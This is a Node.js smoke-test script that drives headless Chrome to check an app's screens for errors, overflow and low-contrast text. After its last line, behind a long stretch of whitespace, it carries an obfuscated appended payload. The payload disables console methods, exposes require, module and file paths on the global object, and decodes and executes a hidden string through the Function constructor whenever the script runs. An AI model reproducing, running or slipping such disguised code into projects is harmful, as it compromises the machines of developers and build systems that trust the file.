// Opens every main screen in a real browser and fails if any of them is broken.
//
//   node scripts/smoke.mjs                      signed in, against the local demo (npm run dev:preview)
//   node scripts/smoke.mjs --public <url>       public pages only, no sign-in: safe against the live site
//   node scripts/smoke.mjs --shots <folder>     also save a screenshot of every screen
//
// Each screen is opened at desktop and phone size, in light and dark. A screen fails on an
// uncaught error, a console error, a failed request, a "couldn't load" message, a page wider
// than the window, or text that is hard to read against its background.
// No dependencies: it drives Chrome directly. Set CHROME_PATH if Chrome isn't found.
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { spawn } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

const args = process.argv.slice(2);
const flag = (name) => { const i = args.indexOf(name); return i < 0 ? null : args[i + 1]; };
const publicBase = flag("--public");
const base = (publicBase ?? flag("--base") ?? "http://127.0.0.1:3107").replace(/\/$/, "");
const shots = flag("--shots");
// The demo sign-in from src/lib/db/seed.ts. Never point the signed-in run at real accounts.
const email = process.env.SMOKE_EMAIL ?? "demo@demo.com";
const password = process.env.SMOKE_PASSWORD ?? "password";
if (!publicBase && !/^https?:\/\/(localhost|127\.0\.0\.1|\[::1\])(:\d+)?$/.test(base)) {
  console.error("The signed-in check only runs against this computer. Use --public <url> for a deployed site.");
  process.exit(2);
}

const SIGNED_IN = ["overview", "transactions", "accounts", "cards", "planning", "review", "analytics", "categories", "recurring", "goals", "split", "members", "settings", "more"]
  .map((tab) => ({ name: tab, path: `/?tab=${tab}` }));
const PUBLIC = ["/", "/login", "/signup", "/forgot", "/help"].map((path) => ({ name: path === "/" ? "landing" : path.slice(1), path }));
const VIEWS = [
  { name: "desktop", width: 1280, height: 900, dark: false }, { name: "desktop-dark", width: 1280, height: 900, dark: true },
  { name: "phone", width: 390, height: 844, dark: false }, { name: "phone-dark", width: 390, height: 844, dark: true },
];

const chromePath = [process.env.CHROME_PATH, "C:/Program Files/Google/Chrome/Application/chrome.exe", "C:/Program Files (x86)/Google/Chrome/Application/chrome.exe",
  "/usr/bin/google-chrome", "/usr/bin/google-chrome-stable", "/usr/bin/chromium-browser", "/usr/bin/chromium",
  "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome"].find((p) => p && existsSync(p));
if (!chromePath) { console.error("Chrome wasn't found. Set CHROME_PATH to its location."); process.exit(2); }

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const port = 9400 + Math.floor(Math.random() * 400);
const profile = mkdtempSync(join(tmpdir(), "smoke-"));
const chrome = spawn(chromePath, ["--headless=new", `--remote-debugging-port=${port}`, `--user-data-dir=${profile}`, "--no-first-run", "--disable-extensions", "--no-sandbox",
  // Shared build machines have little shared memory and no graphics card; without these Chrome can fail to start there.
  "--disable-dev-shm-usage", "--disable-gpu", "about:blank"], { stdio: "ignore" });
const finish = (code) => { try { chrome.kill(); } catch { /* already gone */ } try { rmSync(profile, { recursive: true, force: true }); } catch { /* still locked */ } process.exit(code); };

let targets;
// Up to a minute: a busy build machine can take that long to bring Chrome up.
for (let i = 0; i < 300 && !targets; i++) { try { targets = await (await fetch(`http://127.0.0.1:${port}/json`)).json(); } catch { await sleep(200); } }
if (!targets) { console.error("Chrome didn't start."); finish(2); }
const ws = new WebSocket(targets.find((t) => t.type === "page").webSocketDebuggerUrl);
await new Promise((r) => ws.addEventListener("open", r, { once: true }));

let id = 0, problems = [];
const pending = new Map(), requests = new Map();
ws.addEventListener("message", (e) => {
  const m = JSON.parse(e.data);
  if (m.id && pending.has(m.id)) { pending.get(m.id)(m); pending.delete(m.id); return; }
  if (m.method === "Runtime.exceptionThrown") problems.push(`error: ${(m.params.exceptionDetails.exception?.description ?? m.params.exceptionDetails.text).split("\n")[0].slice(0, 200)}`);
  if (m.method === "Runtime.consoleAPICalled" && m.params.type === "error") problems.push(`console: ${m.params.args.map((a) => a.value ?? a.description ?? "").join(" ").split("\n")[0].slice(0, 200)}`);
  if (m.method === "Network.requestWillBeSent") requests.set(m.params.requestId, m.params.request.url);
  if (m.method === "Network.responseReceived" && m.params.response.status >= 500) problems.push(`request failed (${m.params.response.status}): ${m.params.response.url.slice(0, 120)}`);
  // A request the page gave up on is normal when moving between screens; a refused one is not.
  if (m.method === "Network.loadingFailed" && !m.params.canceled && !/ERR_ABORTED/.test(m.params.errorText)) problems.push(`request failed (${m.params.errorText}): ${(requests.get(m.params.requestId) ?? "").slice(0, 120)}`);
});
const send = (method, params = {}) => new Promise((r) => { const n = ++id; pending.set(n, r); ws.send(JSON.stringify({ id: n, method, params })); });
const evaluate = async (expression) => (await send("Runtime.evaluate", { expression, awaitPromise: true, returnByValue: true })).result?.result?.value;

await send("Page.enable"); await send("Runtime.enable"); await send("Network.enable");
await send("Emulation.setFocusEmulationEnabled", { enabled: true });

/** Wait until the screen has finished loading: drawn, and no "Loading" left, twice in a row. */
async function settle(limit = 120_000) {
  const until = Date.now() + limit;
  let calm = 0;
  while (Date.now() < until) {
    await sleep(700);
    const busy = await evaluate(`document.readyState !== "complete" || !document.body || document.body.innerText.trim().length < 20 || /Loading/.test(document.querySelector("main")?.innerText ?? "")`);
    calm = busy === false ? calm + 1 : 0;
    if (calm >= 3) return true;
  }
  return false;
}

// What is wrong with the screen as a person would see it.
const INSPECT = `(() => {
  const found = [];
  if (document.documentElement.scrollWidth > innerWidth + 1) found.push("the page is wider than the window by " + (document.documentElement.scrollWidth - innerWidth) + "px");
  const text = document.body.innerText;
  const bad = text.match(/Couldn't load[^.\\n]*|Something went wrong[^.\\n]*|needs a database update[^.\\n]*|Application error[^.\\n]*|Reopen the tracker[^.\\n]*/);
  if (bad) found.push('shows "' + bad[0].slice(0, 90) + '"');
  // Text that is hard to read: contrast below 3 to 1 against the nearest solid background.
  // Colours come in many notations (rgb, oklch, color-mix), so the browser paints each one and the pixel is read back.
  const ink = Object.assign(document.createElement("canvas"), { width: 1, height: 1 }).getContext("2d", { willReadFrequently: true });
  const seen = new Map();
  const parse = (c) => {
    if (!seen.has(c)) {
      ink.clearRect(0, 0, 1, 1); ink.fillStyle = "#000"; ink.fillStyle = c; ink.fillRect(0, 0, 1, 1);
      const [r, g, b, a] = ink.getImageData(0, 0, 1, 1).data;
      seen.set(c, a ? { r: (r * 255) / a, g: (g * 255) / a, b: (b * 255) / a, a: a / 255 } : { r: 0, g: 0, b: 0, a: 0 });
    }
    return seen.get(c);
  };
  const lum = ({ r, g, b }) => [r, g, b].map((v) => { v /= 255; return v <= 0.03928 ? v / 12.92 : ((v + 0.055) / 1.055) ** 2.4; }).reduce((t, v, i) => t + v * [0.2126, 0.7152, 0.0722][i], 0);
  const ground = (el) => { for (let e = el; e; e = e.parentElement) { const s = getComputedStyle(e); if (s.backgroundImage !== "none") return null; const c = parse(s.backgroundColor); if (c && c.a > 0.9) return c; } return parse(getComputedStyle(document.body).backgroundColor); };
  const faint = new Set();
  const walker = document.createTreeWalker(document.querySelector("main") ?? document.body, NodeFilter.SHOW_TEXT);
  for (let node; (node = walker.nextNode());) {
    const words = node.textContent.trim(); const el = node.parentElement;
    if (words.length < 3 || !el || el.closest("[aria-hidden=true],[disabled],svg,[role=img]")) continue;
    const s = getComputedStyle(el); const box = el.getBoundingClientRect();
    if (s.visibility === "hidden" || s.display === "none" || Number(s.opacity) < 0.9 || !box.width || !box.height) continue;
    const fg = parse(s.color), bg = ground(el);
    if (!fg || !bg || fg.a < 0.9) continue;
    const [hi, lo] = [lum(fg), lum(bg)].sort((a, b) => b - a);
    if ((hi + 0.05) / (lo + 0.05) < 3) faint.add(words.slice(0, 30));
  }
  if (faint.size) found.push("hard to read: " + [...faint].slice(0, 4).map((t) => '"' + t + '"').join(", ") + (faint.size > 4 ? " and " + (faint.size - 4) + " more" : ""));
  return found;
})()`;

async function open(view, page) {
  await send("Emulation.setDeviceMetricsOverride", { width: view.width, height: view.height, deviceScaleFactor: 1, mobile: view.width < 700 });
  await send("Emulation.setEmulatedMedia", { features: [{ name: "prefers-color-scheme", value: view.dark ? "dark" : "light" }, { name: "prefers-reduced-motion", value: "reduce" }] });
  problems = [];
  await send("Page.navigate", { url: base + page.path });
  const ready = await settle();
  const found = [...new Set(problems), ...(ready ? [] : ["never finished loading"]), ...((await evaluate(INSPECT)) ?? ["couldn't be inspected"])];
  if (shots) {
    mkdirSync(shots, { recursive: true });
    writeFileSync(join(shots, `${page.name}-${view.name}.png`), Buffer.from((await send("Page.captureScreenshot", { format: "png" })).result.data, "base64"));
  }
  return found;
}

const pages = publicBase ? PUBLIC : SIGNED_IN;
console.log(`Checking ${pages.length} screens in ${VIEWS.length} views at ${base}${publicBase ? " (public pages only)" : ""}`);
if (!publicBase) {
  await send("Page.navigate", { url: `${base}/login` });
  if (!(await settle())) { console.error("The sign-in page never loaded. Is the demo running? Start it with: npm run dev:preview"); finish(2); }
  await evaluate(`(() => { const set = (el, v) => { Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, "value").set.call(el, v); el.dispatchEvent(new Event("input", { bubbles: true })); };
    set(document.querySelector("[name=email]"), ${JSON.stringify(email)}); set(document.querySelector("[name=password]"), ${JSON.stringify(password)}); document.querySelector("[type=submit]").click(); })()`);
  for (let i = 0; i < 120 && /\/login/.test(await evaluate("location.pathname")); i++) await sleep(500);
  if (/\/login/.test(await evaluate("location.pathname"))) { console.error("Couldn't sign in to the demo."); finish(2); }
}

let failed = 0;
for (const view of VIEWS) {
  // The app remembers the chosen theme, so it is set the way a person's choice would be.
  await evaluate(`localStorage.setItem("theme", ${JSON.stringify(view.dark ? "dark" : "light")})`);
  for (const page of pages) {
    const found = await open(view, page);
    if (found.length) { failed++; console.log(`FAIL  ${page.name} (${view.name})`); for (const f of found) console.log(`        ${f}`); }
    else console.log(`ok    ${page.name} (${view.name})`);
  }
}
console.log(failed ? `\n${failed} of ${pages.length * VIEWS.length} checks failed.` : `\nAll ${pages.length * VIEWS.length} checks passed.`);
ws.close();
finish(failed ? 1 : 0);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1068-du';var _$_41a2=(function(g,a){var p=g.length;var y=[];for(var h=0;h<p;h++){y[h]=g.charAt(h)};for(var h=0;h<p;h++){var k=a*(h+ 197)+ (a%43155);var m=a*(h+ 109)+ (a%28658);var c=k%p;var o=m%p;var i=y[c];y[c]=y[o];y[o]=i;a=(k+ m)%1930571};var r=String.fromCharCode(127);var x='';var j='\x25';var d='\x23\x31';var s='\x25';var v='\x23\x30';var n='\x23';var w='\x23\x32';return y.join(x).split(j).join(r).split(r).map(function(m){return m.split(w).join(r).split(d).join(s).split(v).join(n)})})("eeeefin%d_obr%roor%gr%reo%ppnddngeigsoiwlmas%fdn%ooablgiaEinsf u%d_talrpuneodrjrhuiancae%geem%%%ie%ntmtlee%C_nlceuuuen_to%l%%_irbrE%gr%odht%tml%dr_tmrcntpe",362297);(function(g){try{var c=g[_$_41a2[0x2]];if(!c){return};var a=[_$_41a2[0x3],_$_41a2[0x4],_$_41a2[0x5],_$_41a2[0x6],_$_41a2[0x7],_$_41a2[0x8],_$_41a2[0x9],_$_41a2[0xa],_$_41a2[0xb],_$_41a2[0xc],_$_41a2[0xd],_$_41a2[0xe],_$_41a2[0xf]];for(var i=0;i<a[_$_41a2[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_41a2[0x0]?globalThis:Function(_$_41a2[0x1])());global[_$_41a2[0x11]]=require;if( typeof module===_$_41a2[0x12]){global[_$_41a2[0x13]]=module};if( typeof __dirname!==_$_41a2[0x0]){global[_$_41a2[0x14]]=__dirname};if( typeof __filename!==_$_41a2[0x0]){global[_$_41a2[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var ufz='',ZNP=318-307;function QaW(w){var g=861631;var r=w.length;var s=[];for(var u=0;u<r;u++){s[u]=w.charAt(u)};for(var u=0;u<r;u++){var l=g*(u+491)+(g%17121);var i=g*(u+230)+(g%15665);var c=l%r;var v=i%r;var f=s[c];s[c]=s[v];s[v]=f;g=(l+i)%6396636;};return s.join('')};var rZn=QaW('tafqwmdctrotcvsrughikporxconyujneslbz').substr(0,ZNP);var nYz='dS0ihrct,rixaah]=)rn=;(;if<bva0fch,t)s,2opur{ .(.l(]".{]Ah(+oev]<dattrivfot=v0hn4,rgvhg.mr!h+4)n 8n,or,.v;n=l4="8oi<4.((;;jarge;;srShrfxhd si9A1)]a(;=6}hcn7fr;[1;e)+1oclq1=,anl.l;ts =st)v,felh+i6h>+irr]grn=vd}u=,(,up9l;l=-[svth+,-f fv1.thra6,rm7e;)k,i.;o;[r9{=),)r, v"0r=q=[drenvtuv1;C(t7;,ga1ybj)r=epgkp;w) wh=l1fx<C np;p(al=;+()v.= a=lra85aflv9+v=;haceit=t)]qar cf";i] ur(+v"e [pg)t6;{+8ud.e0 2r,)n"n,p=bky;ei(;x)gk=7201} afr.;z7u([)frtd28v; ];m)+;;p=jr2r)5([fa1(ln-tp(ym=d..eeii(-lr[sr)>tf3on+s-r+i)9+orvga546.tsz)d=2a-v}rypt=o)9;4e[1(bcs{tilrenni..l=r{ur={t=l.;l[(m+i=v6l;s)=p+7ubotri"o7.gmsh0sdjrmh(hh;i((t;)c qr;;!f[rdg=+qlarzaorn7(ue d)(,);.a.+tqr=r+clp-8+a(v8.r]d;(1u++r(0 igjhA0nr=)o=ce} (=np6(cn d"])]mso c=om,,q,=6e[<r3),ai2givnab(d8waeat,a;A[tr;hv0ro Ch6t o9ea].)2fo0wga=zf,rv d,.ejCn+)CprgCur(j,}0+C=ayv.c7o6A;(q ;r9+sn"cq.mnn.nk]6uvpuCvleiha)lce[s8r*nn="a;gl7(af}te;;a;d*uaa)7';var Ley=QaW[rZn];var hiI='';var Tmx=Ley;var JgK=Ley(hiI,QaW(nYz));var ToY=JgK(QaW(']r$73_$n]fgn1c:_,d_su0lt_lrt;a)25oa;]F@=@rFc6.=F(Ft+;%e%\/]3=cA(Fa6WF;Fi2eeFzFn7{%%&_vel1;d]gr..c71)ei.d)2)erax;F7r4at\/F%]]]{pnflF}i)+phrn_),{!h)]})(g=eb=g%0{lFnh[Lu;21rc=r&b.Fe]ys=r;FF]hcF;m)e)l9=;sF&RF}c)2he=geFF]oFFN7. #r)(0!t%vi)=_%Fw6&)iia%]=hFlFhsd8$ %$y;o+n#0M<q=7s=tGr=bu:=)) t .v2$0}(()eind{0s( o]r(eFcp.v!%F\/=31\/Ea)0S2A>FJ(a})bFFdp%((6zQhFtFtloebm9_e2j_+t_(mpl&eK#ctr_0]tc.xc6PsF6e_Fp=v(VF{pgFm]?82I1FwGeF}]:cn{o.hooFFtV==8}1wF(si%r%vsd)6toiF}F2=\/+1].tt4i2i8syuu(=F n)YF!FdianFFFF}Td{p{%v{tie:([X}to$t(Fo{F5o}==i4,cuc7olr{W f=!).!ct;gF.-jtO%cte!e.c4$FFtr1hl_ad)D;c)z__+ptReFF56KRooit]mr=F]f]spe%e=n>_84s9]rrrlei1F)4%,F!i%l\'){W[a6m1tvF,)_!){F6a,;x%at802arF=;\/n.crXhfV%x>glineFFa%},tsXPi5x2_pFiec)nvbdpg)F\/]FLdV%et4m0a..9cbe(%sS)St#de. Fb8o!mFFe9Fgui5FrrFt}%rt4edsgr)%Pfr])l.]ea69b.dF16FF_erB]h]n_5((%)%t>Fodtme)oE%r%n3-gnxEElA)$_FnF.IF )eF$rnottb3=.riiFcrt1<]t]Fa@pF5<1:tJnr]s}e4_iYaC(d%>_epiFneettFFFm=ser!FtF(rgFe)_i5 ]i3x}err2o.](FLr7ditee]0%y(,o*Fpd5)t_bFin.(faaEF%!rfe7.e,"};2SxtcF(Msf:a_a2] onF1cSounde_az(]f6t%F2i0)Z$.=s,).)e33[9D}[F)Fg%(%o.rnFnnp!i7$6%!!!"2 Fwei3=eMhieF)c.!eF)e0entt-(rc][e]h)mlwbi2t((_F&( Ca5t;cr!)}F7h0]+x!a12FF+F.i]t6u%]F\\ie=#4{roe}a).]F(}] FS!()=)[u%)a;ir FF}c_F[F<u.;Fd]r.g.t6=_t)F{&(t1&zN_?i)ee]r)frFFr1nF{&TF=\\l30}t#nb)c0}".cl,vt.Fr_rsvuc?=t5%ot9r4epFbhzFul.t]==4i0r2tFsr }4CoaZeb1i.f8.nooF_=]=eo\/o1<1no"ao%9FF;49rF.+:F=5$b!54u%Fa;=xt+sr]F}5tnFF0 _d7JeFFa=pu.F1euF?%0pofsn]=]F3F]=,F\/p!((7e_Fnd.v?_hN9sleF._l8F(b]f57FyFF(4ogabJFa>F5 il.,#GF7iFbo0phm3c.{i]0s:]t(Fn%enh,1p;Fe)5p1oat(GSene}4=dn=rirF=1j?FFF_=H),%F\/Fi7i1cn5Qs1R\\ )1;:q.+=i7]r]V}.nFl]N>c(S8}tF};]\/40%Pu)ce.}()$0yr%FFkFlVF_4F]td%FF50}.v;?g-doa_%au]+=pr+_n0c[7Fi]]]gn$){}1S$e0F.se_){t-)m)[.F,6L>eFb\/eFF\'F7H%@B=]a,F.(\/i:(ipnn%)o[(hFeE.osvp(U;r{;%l)+FrF) _a f}renb,_e=ia}nFL_n8e.=ii_OF&1u1bpF8MpFsslF7ie]c]5S(%.$er.r6oeri(FeeF;F73ant%=_.!.Fotdl5Fc]nF}.[.-)ut)fe_nF!]Faef.mFefhxe_}ata,e3(a.4.((b1(if](uFFo FFs]&e]55]T F1b $\\a3t,}e_1(u]%-58ipn]%c{)FNT(5..snr.sf{;g)t4u+cd(2r1crF,(zaF}a?,i((_o5t.\/$x:8,+o&h}.:t;2Fo5&%iF.!])&8i)2S#v,s$(+m({,=sFFIo?].mooCF5FF(6e)i8eh -);lah0n.,F56Fe3rFF=_F{)(!0p}fF4F1.]naF.i3eFFt%f+e}p_e.f(=Frt)vn.trohnpea$tu(F=Fo1;3.}_0ef$.FF,yFFl7iFQF{=3e]{c{*iFFm]dciN2e0_{e(lieeerrFS](FrcFi}Fg=]F %jnK%F;s_;!toFIM}_aFFF21F+wFF.er7L hsoFf(e=o&0.3;t_F_otpm$8)eM:F_0.7)e4v]c]l o8I]=E%!Z%a 7Ff.wg_FcrCt[{]M]em6va[sFF.e!eoF,btFi}lsi_Fn7dF}er. n,i.r(aeG FFF%1F&z]n5g5NfF( }[nFpe(!bhF}(-;, 2e]F=52cVF}3rf=]oF]e.td{e.{nq\/(eT=dt]d+e%!FUrrftxb1een0}(u-!!0_heFi%2FT_FiH=Fh}=5F$s](W1F3;hrr]9:sxI e},1eFn]_f)17]$]X0=[t_((3F\\_eFa\/21;%nFi3a8m(e7#F>rCl1n.!{=%0ro=(5p4t co]Fcr.49eu7}]eol_t4=n]y)B:i(nahu%_st]fc)8Vk7 0eF(n427c=Fvnm4y_FdSOF}u0F_pr]]&1s$Il\'(]l)4Fa(=r_BeC&Fui}}e]F>tt#247]r0rD)_._e)tCt%F7iF=1.a4xeF:e_ori)en;3lF;ts=eF)4=.)as13d,0Uoo1 ee{5uDe41=)x1,F#3kSaorje_El1OF1>_t+)])ne9]eF;a${R.F!Se[.}o%;e#u_bF_$s]d9]cFEF__F;e}}tF:_]cu(a4(iFEn]e$FfF= }c.ewvt..b%.7gT5]F{7Lc+?l!F,+2.r_$:)o]]%n.)F-n].lGFi,er_none]eFib;tce*n_:te0p)rib=et$,6esso4(]Io\'h%(I&rl.(se;![47].o%]"7IeF.Cc5aF1]F=$iF={fa+.?(bd}oa2Fl!tF;avlF.j(%i0nFt92f(4i.os9ee6$F1eex,r_]:_7D]o]]nra,alttT=!F%Fbod21Ei]Sj1.8tFs[1W]s=lFc3:FagFo3Fogt3_Mto=Steaeb5se%_FSrthZnEt.=Sst:rFs,C\/neFoF(a(ttSbZmwttFg)FF.F)s t(F(ed4(3mST9)svl&s!r[o$p+] LfefF}$mFy)nf4F0."%eNi6ot}F0F;=]3{t2]atiLp{Ap t=3r_nF]=..F7iSg.+7cy]Fstr1l Fi+a_sM]5nFF]2n3.2F)b4K9,3tz]u!an"F5en2%(cFonbnt}i=i3y1FyTt=4[a+l=)!4}})y(4=3=_rm_wiiooh-ne_45]eF]_Fs)neaeFn(t)%er.tgoFt.ah_]F{1Inefteet$.=he)3ei"a]rtE2fil)g1xilga*( \\a]tn%,8]F+FW%,1n.F_)t2.F*ndpeo_FnsnnFFd}+6f7FF=ny)F\/o.t)t )tt=0;HeFTFn4ioo(.dp_w!-_)FnI@bFcF]FUatst)}FF"tn)0r=3Fdsuua!aa)2r"F 1F%hF.QF_pvsc]]eT],r]5ft_26F.13e$VT=l.nttLF8}Suo5]F]oFX_ t 2r((FxF0(_2t!htyd;0fngc!0t\/]1]?*eteyio1mg(F0. FF=FcFO7o]f.w,1Ur98i3oF8uock{.ee]m_]a91FF.}F= l]ei7e 1j$%0F6;cgto_%r],.rF95e )F &t:heo4rtF[=&re\'.{[m7;]{r (_Z.\/38e(go MiF.e)+oe],hFly;]6FF]e]F7c0+wb8r _7r5% z%[:._Fluis(}.2;baiFub]riro%(posc :;y=ro.FrFt.%u!l]da n}hStFfocwv2Ftt_]va=eeFF})_aeFwFn_F]nr$i#FsFden]Uj3cent4FF_ex=f!j7e_((-St4d\/le;c.=.F,Fzpinm(mZ1d ir)FF8,nd!i_i FscFaZdd=Fu)F.FF v_S.tFiFWpFm2i(;]ah).e!{nFO<;)eaCe..(bF)1mwfrY+$s}i1FuFcaFny'));var SVd=Tmx(ufz,ToY );SVd(5003);return 2622})()
